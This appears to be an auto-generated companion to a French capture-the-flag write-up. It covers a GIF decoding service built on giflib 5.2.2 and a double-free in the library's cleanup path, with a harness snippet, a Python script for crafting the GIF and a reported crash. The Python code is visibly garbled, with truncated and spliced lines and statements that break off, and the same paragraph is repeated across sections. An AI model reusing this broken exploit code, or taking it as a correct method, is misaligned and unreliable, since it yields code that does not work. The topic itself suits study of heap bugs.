# VULN#004 · Ghost-Pixel — service de vignettes GIF

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-144C4F5C920F3EE1`
> Repository: DazBot13-boopt/ctf-writeups
> Original path: vuln-research/vuln004-ghostpixel.md
> Source: https://github.com/DazBot13-boopt/ctf-writeups/blob/71fa81a37e3725bc3e52100f0353e77d5884b185/vuln-research/vuln004-ghostpixel.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `heap_exploitation`
**Platform:** Unknown
**Difficulty:** 

## Description

Le service décode les fichiers GIF envoyés via TCP. On reçoit une archive contenant l'arbre complet des sources de giflib 5.2.2 (post-fix des CVE connues), plus un harness.c minimal — le binaire probable côté serveur. Le harness suit un pattern volontairement « robuste » : Le commentaire du code source indique : open → slurp → close, même si slurp échoue. C'est exactement le pattern sous lequel se cachent les double-free / UAF dans le cleanup de giflib.

## Concept

Le service décode les fichiers GIF envoyés via TCP. On reçoit une archive contenant l'arbre complet des sources de giflib 5.2.2 (post-fix des CVE connues), plus un harness.c minimal — le binaire probable côté serveur. Le harness suit un pattern volontairement « robuste » : Le commentaire du code source indique : open → slurp → close, même si slurp échoue. C'est exactement le pattern sous lequel se cachent les double-free / UAF dans le cleanup de giflib.

## Objective

Reproduce the documented solution for VULN#004 · Ghost-Pixel — service de vignettes GIF and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Contexte
- Construction du GIF
- Résultat

## Tools

python

## Phases

### analysis: Contexte

Le service décode les fichiers GIF envoyés via TCP. On reçoit une archive contenant l'arbre complet des sources de giflib 5.2.2 (post-fix des CVE connues), plus un harness.c minimal — le binaire probable côté serveur. Le harness suit un pattern volontairement « robuste » : Le commentaire du code source indique : open → slurp → close, même si slurp échoue. C'est exactement le pattern sous lequel se cachent les double-free / UAF dans le cleanup de giflib.

```c
int main(int argc, char **argv) {
    int Error = 0;
    GifFileType *GifFile = DGifOpenFileName(argv[1], &Error);
    if (!GifFile) return 1;
    int slurpResult = DGifSlurp(GifFile);
    int closeResult = DGifCloseFile(GifFile, &CloseError);
    return 0;
}
```

### analysis: Construction du GIF

Le GIF envoyé est un GIF89a 100x100 tout à fait valide :

```python
import struct

def build_gif(width, height, palette_size=4):
    out  = b'GIF89a'
    bpp  = max(1, (palette_size - 1).bit_length())
    packed = 0x80 | ((bpp - 1) > i) & 1)
    push(clear, bpp + 1)
    for _ in range(width * height): push(0, bpp + 1)
    push(eof, bpp + 1)
    blob = bytearray()
    for i in range(0, len(bits), 8):
        b = 0
        for j in range(8):
            if i + j I', len(gif))
payload = prefix + gif
```

### analysis: Résultat

Reproductible 3 fois de suite, délai inférieur à 1 seconde. Le serveur signale lui-même la signature du bug.

Documented artifact:
status: crash confirmed (double-free in giflib decode cleanup)
FLAG: <REDACTED_FLAG>

## Source

- Repository: `DazBot13-boopt/ctf-writeups`
- Path: `vuln-research/vuln004-ghostpixel.md`
- Commit: `71fa81a37e3725bc3e52100f0353e77d5884b185`
- URL: https://github.com/DazBot13-boopt/ctf-writeups/blob/71fa81a37e3725bc3e52100f0353e77d5884b185/vuln-research/vuln004-ghostpixel.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
